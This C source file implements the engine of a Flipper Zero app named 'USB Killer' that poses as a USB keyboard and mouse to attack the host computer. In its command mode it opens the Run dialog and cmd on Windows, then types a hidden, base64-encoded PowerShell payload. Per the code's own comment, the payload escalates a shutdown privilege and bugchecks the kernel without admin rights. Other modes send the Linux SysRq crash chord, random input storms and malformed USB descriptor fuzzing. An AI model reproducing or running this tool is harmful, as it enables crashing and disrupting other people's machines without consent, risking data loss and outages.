#include "usb_killer_engine.h"

#include "usb_killer_descriptors.h"

#include <furi.h>
#include <furi_hal.h>
#include <furi_hal_usb.h>
#include <furi_hal_usb_hid.h>
#include <furi_hal_usb_tinyusb_composite.h>

#include <stdio.h>
#include <string.h>

#define TAG "UsbKiller"

#define ENGINE_STACK_SIZE 6144
#define ENUM_TIMEOUT_MS   500
#define DETACH_SETTLE_MS  30

struct UsbKillerEngine {
    FuriThread* thread;
    FuriMutex* mutex;
    UsbKillerConfig config;
    UsbKillerStatus status;
    volatile bool stop;
    uint32_t rng;
    uint32_t start_tick;
};

static const FuriHalUsbHidConfig hid_config = {
    .vid = 0,
    .pid = 0,
    .manuf = "Flipper Devices Inc.",
    .product = "USB Killer",
};

static uint32_t engine_rng_next(UsbKillerEngine* engine) {
    uint32_t x = engine->rng;
    x ^= x << 13;
    x ^= x >> 17;
    x ^= x << 5;
    engine->rng = x ? x : 0x9E3779B9;
    return engine->rng;
}

static bool engine_install_stock(UsbKillerEngine* engine) {
    if(furi_hal_usb_get_config()) {
        furi_hal_usb_set_config(NULL, NULL);
        furi_delay_ms(DETACH_SETTLE_MS);
    }
    if(!furi_hal_usb_set_config(&usb_hid, (void*)&hid_config)) return false;

    /* Enumeration time is host-dependent. Do not gate the burst on it: the
     * report calls no-op while unmounted and start flowing once mounted. */
    for(uint32_t waited = 0; waited < ENUM_TIMEOUT_MS && !engine->stop; waited += 20) {
        if(furi_hal_hid_is_connected()) break;
        furi_delay_ms(20);
    }
    return true;
}

static bool engine_install_fuzz(UsbKillerEngine* engine, const UsbKillerDescriptor* descriptor) {
    if(furi_hal_usb_get_config()) {
        furi_hal_usb_set_config(NULL, NULL);
        furi_delay_ms(DETACH_SETTLE_MS);
    }
    if(!furi_hal_usb_hid_fuzz_descriptor_set(descriptor->data, descriptor->length)) {
        return false;
    }
    if(!furi_hal_usb_set_config(&usb_hid_fuzz, (void*)&hid_config)) return false;

    /* Malformed descriptors are frequently rejected outright. Give the host
     * a moment to enumerate, then sweep on regardless: a descriptor that
     * never mounts is still a completed test. */
    for(uint32_t waited = 0; waited < ENUM_TIMEOUT_MS && !engine->stop; waited += 20) {
        if(furi_hal_hid_is_connected()) break;
        furi_delay_ms(20);
    }
    return !engine->stop;
}

static void engine_detach(void) {
    if(furi_hal_usb_get_config()) {
        furi_hal_usb_set_config(NULL, NULL);
        furi_delay_ms(DETACH_SETTLE_MS);
    }
}

/* One-shot Windows payload. SeShutdownPrivilege is present but disabled in a
 * standard user token; RtlAdjustPrivilege enables it, then NtRaiseHardError
 * with ResponseOption 6 (shutdown system) bugchecks the kernel. No admin
 * token, no driver install, no user prompt. */
static const char windows_bsod_payload[] =
    "powershell -NoP -W H -EncodedCommand "
    "JABzAD0AJwB1AHMAaQBuAGcAIABTAHkAcwB0AGUAbQA7AHUAcwBpAG4AZwAgAFMAeQBzAHQAZQBtAC4AUgB1AG4AdABpAG0A"
    "ZQAuAEkAbgB0AGUAcgBvAHAAUwBlAHIAdgBpAGMAZQBzADsAcAB1AGIAbABpAGMAIABzAHQAYQB0AGkAYwAgAGMAbABhAHMA"
    "cwAgAEIAewBbAEQAbABsAEkAbQBwAG8AcgB0ACgAIgBuAHQAZABsAGwALgBkAGwAbAAiACkAXQBwAHUAYgBsAGkAYwAgAHMA"
    "dABhAHQAaQBjACAAZQB4AHQAZQByAG4AIAB1AGkAbgB0ACAAUgB0AGwAQQBkAGoAdQBzAHQAUAByAGkAdgBpAGwAZQBnAGUA"
    "KABpAG4AdAAgAHAALABiAG8AbwBsACAAZQAsAGIAbwBvAGwAIAB0ACwAbwB1AHQAIABiAG8AbwBsACAAbwApADsAWwBEAGwA"
    "bABJAG0AcABvAHIAdAAoACIAbgB0AGQAbABsAC4AZABsAGwAIgApAF0AcAB1AGIAbABpAGMAIABzAHQAYQB0AGkAYwAgAGUA"
    "eAB0AGUAcgBuACAAdQBpAG4AdAAgAE4AdABSAGEAaQBzAGUASABhAHIAZABFAHIAcgBvAHIAKAB1AGkAbgB0ACAAcwAsAHUA"
    "aQBuAHQAIABuACwAdQBpAG4AdAAgAG0ALABTAHkAcwB0AGUAbQAuAEkAbgB0AFAAdAByACAAYQAsAHUAaQBuAHQAIAByACwA"
    "bwB1AHQAIAB1AGkAbgB0ACAAbwApADsAcAB1AGIAbABpAGMAIABzAHQAYQB0AGkAYwAgAHYAbwBpAGQAIABLACgAKQB7AGIA"
    "bwBvAGwAIABiADsAdQBpAG4AdAAgAHUAOwBCAC4AUgB0AGwAQQBkAGoAdQBzAHQAUAByAGkAdgBpAGwAZQBnAGUAKAAxADkA"
    "LAB0AHIAdQBlACwAZgBhAGwAcwBlACwAbwB1AHQAIABiACkAOwBCAC4ATgB0AFIAYQBpAHMAZQBIAGEAcgBkAEUAcgByAG8A"
    "cgAoADMAMgAyADEAMgAyADUANQAwADYAdQAsADAALAAwACwAUwB5AHMAdABlAG0ALgBJAG4AdABQAHQAcgAuAFoAZQByAG8A"
    "LAA2ACwAbwB1AHQAIAB1ACkAOwB9AH0AJwA7AEEAZABkAC0AVAB5AHAAZQAgACQAcwA7AFsAQgBdADoAOgBLACgAKQA=";

static uint32_t engine_tap_key(uint16_t key) {
    furi_hal_hid_kb_press(key);
    furi_hal_hid_kb_release(key);
    return 2;
}

static uint32_t engine_type_text(UsbKillerEngine* engine, const char* text) {
    uint32_t reports = 0;
    for(; *text && !engine->stop; text++) {
        uint16_t key = HID_ASCII_TO_KEY((uint8_t)*text);
        if(key == HID_KEYBOARD_NONE) continue;
        reports += engine_tap_key(key);
        furi_delay_ms(12);
    }
    return reports;
}

static uint32_t engine_send_windows_command(UsbKillerEngine* engine) {
    uint32_t reports = 0;

    /* Clear focus, open Run, launch cmd, then feed the encoded payload into
     * the console. Run's edit control has a short limit; cmd's does not. */
    reports += engine_tap_key(KEY_MOD_LEFT_GUI | HID_KEYBOARD_D);
    furi_delay_ms(400);
    reports += engine_tap_key(KEY_MOD_LEFT_GUI | HID_KEYBOARD_R);
    furi_delay_ms(900);

    reports += engine_type_text(engine, "cmd");
    reports += engine_tap_key(HID_KEYBOARD_RETURN);
    furi_delay_ms(2500);

    reports += engine_type_text(engine, windows_bsod_payload);
    reports += engine_tap_key(HID_KEYBOARD_RETURN);
    furi_delay_ms(1500);

    return reports;
}

/* Valid-report storm: random keyboard chords, consumer usages, mouse teleports
 * and button mashing. Exercises the host input stack through normal paths. */
static uint32_t engine_storm_burst(UsbKillerEngine* engine) {
    uint32_t reports = 0;
    const uint16_t burst = engine->config.burst;

    for(uint16_t i = 0; i < burst && !engine->stop; i++) {
        if(engine->config.sysrq && (i % 64) == 0) {
            /* Linux magic SysRq crash chord: Alt+SysRq+C. The chord only has
             * an effect where kernel.sysrq permits the 'c' action. */
            furi_hal_hid_kb_press(KEY_MOD_LEFT_ALT | HID_KEYBOARD_PRINT_SCREEN);
            furi_hal_hid_kb_press(HID_KEYBOARD_C);
            furi_hal_hid_kb_release_all();
            reports += 3;
        }

        uint32_t dice = engine_rng_next(engine) % 3;

        if(dice == 0) {
            uint16_t mods = (uint16_t)((engine_rng_next(engine) & 0xFF) << 8);
            uint8_t key_a = (uint8_t)(0x04 + (engine_rng_next(engine) % 0xE0));
            uint8_t key_b = (uint8_t)(0x04 + (engine_rng_next(engine) % 0xE0));

            furi_hal_hid_kb_press((uint16_t)(mods | key_a));
            furi_hal_hid_kb_press((uint16_t)(mods | key_b));
            furi_hal_hid_kb_release_all();
            reports += 3;
        } else if(dice == 1) {
            uint16_t usage = (uint16_t)engine_rng_next(engine);
            if(usage == 0) usage = 0x0001;
            furi_hal_hid_consumer_key_press(usage);
            furi_hal_hid_consumer_key_release(usage);
            reports += 2;
        } else {
            int8_t dx = (int8_t)engine_rng_next(engine);
            int8_t dy = (int8_t)engine_rng_next(engine);
            uint8_t button = (uint8_t)(engine_rng_next(engine) & 0x07);

            furi_hal_hid_mouse_move(dx, dy);
            furi_hal_hid_mouse_press(button);
            furi_hal_hid_mouse_release(button);
            reports += 3;
        }
    }

    return reports;
}

static uint32_t engine_raw_burst(UsbKillerEngine* engine) {
    uint32_t reports = 0;
    const uint16_t burst = engine->config.burst;

    for(uint16_t i = 0; i < burst && !engine->stop; i++) {
        uint8_t payload[FURI_HAL_USB_HID_FUZZ_MAX_REPORT];
        uint8_t length =
            (uint8_t)(1 + (engine_rng_next(engine) % FURI_HAL_USB_HID_FUZZ_MAX_REPORT));
        uint8_t report_id =
            (engine_rng_next(engine) & 0x0F) == 0 ? (uint8_t)engine_rng_next(engine) : 0;

        for(uint8_t b = 0; b < length; b++) {
            payload[b] = (uint8_t)engine_rng_next(engine);
        }

        if(furi_hal_usb_hid_fuzz_send(report_id, payload, length)) {
            reports++;
        }
    }

    return reports;
}

static bool engine_expired(UsbKillerEngine* engine, uint32_t cycles) {
    if(engine->stop) return true;
    if(engine->config.cycles && cycles >= engine->config.cycles) return true;
    if(engine->config.duration_s &&
       furi_get_tick() - engine->start_tick >= (uint32_t)engine->config.duration_s * 1000) {
        return true;
    }
    return false;
}

static void engine_publish(
    UsbKillerEngine* engine,
    uint32_t reports,
    uint32_t descriptors,
    uint32_t cycles,
    const char* status) {
    furi_mutex_acquire(engine->mutex, FuriWaitForever);
    engine->status.reports = reports;
    engine->status.descriptors = descriptors;
    engine->status.cycles = cycles;
    engine->status.usb_connected = furi_hal_hid_is_connected();
    engine->status.elapsed_ms = furi_get_tick() - engine->start_tick;
    snprintf(engine->status.status, sizeof(engine->status.status), "%s", status);
    furi_mutex_release(engine->mutex);
}

static int32_t engine_thread(void* context) {
    UsbKillerEngine* engine = context;
    FuriHalUsbInterface* previous = furi_hal_usb_get_config();
    uint32_t reports = 0;
    uint32_t descriptors = 0;
    uint32_t cycles = 0;
    const char* final_status = "DONE";
    bool usb_ok = false;

    if(previous) {
        furi_hal_usb_set_config(NULL, NULL);
        furi_delay_ms(DETACH_SETTLE_MS);
    }

    if(engine->config.mode == UsbKillerModeStorm) {
        engine_publish(engine, reports, descriptors, cycles, "HID STORM");
        usb_ok = engine_install_stock(engine);
    }

    while(!engine_expired(engine, cycles)) {
        if(engine->config.mode == UsbKillerModeCommand) {
            engine_publish(engine, reports, descriptors, cycles, "COMMAND");
            if(engine_install_stock(engine)) {
                uint32_t waited = 0;
                while(!furi_hal_hid_is_connected() && waited < 5000 && !engine->stop) {
                    furi_delay_ms(50);
                    waited += 50;
                }

                if(furi_hal_hid_is_connected() && !engine->stop) {
                    reports += engine_send_windows_command(engine);
                    final_status = "SENT";
                } else {
                    final_status = "NO USB";
                }
            } else {
                final_status = "USB FAIL";
            }
            break;
        }

        if(engine->config.mode == UsbKillerModeStorm) {
            if(!usb_ok) usb_ok = engine_install_stock(engine);
            if(!usb_ok) {
                engine_publish(engine, reports, descriptors, cycles, "USB FAIL");
                furi_delay_ms(250);
                continue;
            }
            engine_publish(engine, reports, descriptors, cycles, "STORM");
            reports += engine_storm_burst(engine);
            cycles++;
        } else if(engine->config.mode == UsbKillerModeFuzz) {
            const UsbKillerDescriptor* desc = usb_killer_descriptor_at(
                (uint16_t)(engine->config.desc_start + descriptors));

            engine_publish(engine, reports, descriptors, cycles, desc->name);
            if(engine_install_fuzz(engine, desc)) {
                reports += engine_raw_burst(engine);
                descriptors++;
            }
            engine_detach();
            cycles++;
        } else {
            if((cycles & 1) == 0) {
                engine_publish(engine, reports, descriptors, cycles, "STORM");
                if(engine_install_stock(engine)) {
                    reports += engine_storm_burst(engine);
                }
                engine_detach();
            } else {
                const UsbKillerDescriptor* desc = usb_killer_descriptor_at(
                    (uint16_t)(engine->config.desc_start + descriptors));

                engine_publish(engine, reports, descriptors, cycles, desc->name);
                if(engine_install_fuzz(engine, desc)) {
                    reports += engine_raw_burst(engine);
                    descriptors++;
                }
                engine_detach();
            }
            cycles++;
        }

        if(engine->config.delay_ms) {
            furi_delay_ms(engine->config.delay_ms);
        }
    }

    furi_hal_hid_kb_release_all();
    furi_hal_hid_consumer_key_release_all();
    furi_hal_hid_mouse_release(0);
    engine_detach();

    if(previous) {
        if(!furi_hal_usb_set_config(previous, NULL)) {
            FURI_LOG_W(TAG, "could not restore previous USB interface");
        }
    }

    engine_publish(engine, reports, descriptors, cycles, final_status);
    furi_mutex_acquire(engine->mutex, FuriWaitForever);
    engine->status.active = false;
    engine->status.usb_connected = false;
    furi_mutex_release(engine->mutex);
    return 0;
}

UsbKillerEngine* usb_killer_engine_alloc(void) {
    UsbKillerEngine* engine = calloc(1, sizeof(UsbKillerEngine));
    engine->mutex = furi_mutex_alloc(FuriMutexTypeNormal);
    engine->rng = furi_hal_random_get() | 1;
    snprintf(engine->status.status, sizeof(engine->status.status), "READY");
    return engine;
}

void usb_killer_engine_free(UsbKillerEngine* engine) {
    furi_assert(engine);
    usb_killer_engine_stop(engine);
    furi_mutex_free(engine->mutex);
    free(engine);
}

bool usb_killer_engine_start(UsbKillerEngine* engine, const UsbKillerConfig* config) {
    furi_assert(engine);
    furi_assert(config);

    if(engine->thread) {
        engine->stop = true;
        furi_thread_join(engine->thread);
        furi_thread_free(engine->thread);
        engine->thread = NULL;
    }

    if(furi_hal_usb_is_locked()) {
        furi_mutex_acquire(engine->mutex, FuriWaitForever);
        snprintf(engine->status.status, sizeof(engine->status.status), "USB LOCKED");
        furi_mutex_release(engine->mutex);
        return false;
    }
    if(furi_hal_usb_composite_is_installed()) {
        furi_mutex_acquire(engine->mutex, FuriWaitForever);
        snprintf(engine->status.status, sizeof(engine->status.status), "USB BUSY");
        furi_mutex_release(engine->mutex);
        return false;
    }

    engine->stop = false;
    engine->start_tick = furi_get_tick();
    engine->rng ^= engine->start_tick | 1;

    furi_mutex_acquire(engine->mutex, FuriWaitForever);
    engine->config = *config;
    if(engine->config.name[0] == '\0') {
        snprintf(engine->config.name, sizeof(engine->config.name), "Custom");
    }
    if(engine->config.burst == 0) engine->config.burst = 256;
    memset(&engine->status, 0, sizeof(engine->status));
    engine->status.active = true;
    snprintf(engine->status.status, sizeof(engine->status.status), "ARMING");
    furi_mutex_release(engine->mutex);

    engine->thread = furi_thread_alloc();
    furi_thread_set_name(engine->thread, "UsbKiller");
    furi_thread_set_stack_size(engine->thread, ENGINE_STACK_SIZE);
    furi_thread_set_callback(engine->thread, engine_thread);
    furi_thread_set_context(engine->thread, engine);
    furi_thread_start(engine->thread);
    return true;
}

void usb_killer_engine_stop(UsbKillerEngine* engine) {
    furi_assert(engine);

    if(!engine->thread) {
        furi_mutex_acquire(engine->mutex, FuriWaitForever);
        engine->status.active = false;
        furi_mutex_release(engine->mutex);
        return;
    }

    engine->stop = true;
    furi_thread_join(engine->thread);
    furi_thread_free(engine->thread);
    engine->thread = NULL;

    furi_mutex_acquire(engine->mutex, FuriWaitForever);
    engine->status.active = false;
    furi_mutex_release(engine->mutex);
}

void usb_killer_engine_get_status(UsbKillerEngine* engine, UsbKillerStatus* status) {
    furi_assert(engine);
    furi_assert(status);
    furi_mutex_acquire(engine->mutex, FuriWaitForever);
    *status = engine->status;
    furi_mutex_release(engine->mutex);
}

const char* usb_killer_mode_name(UsbKillerMode mode) {
    switch(mode) {
    case UsbKillerModeStorm:
        return "STORM";
    case UsbKillerModeFuzz:
        return "FUZZ";
    case UsbKillerModeCombo:
        return "COMBO";
    case UsbKillerModeCommand:
        return "COMMAND";
    default:
        return "?";
    }
}

bool usb_killer_mode_parse(const char* text, UsbKillerMode* mode) {
    if(strcmp(text, "storm") == 0) {
        *mode = UsbKillerModeStorm;
        return true;
    }
    if(strcmp(text, "fuzz") == 0) {
        *mode = UsbKillerModeFuzz;
        return true;
    }
    if(strcmp(text, "combo") == 0) {
        *mode = UsbKillerModeCombo;
        return true;
    }
    if(strcmp(text, "command") == 0) {
        *mode = UsbKillerModeCommand;
        return true;
    }
    return false;
}
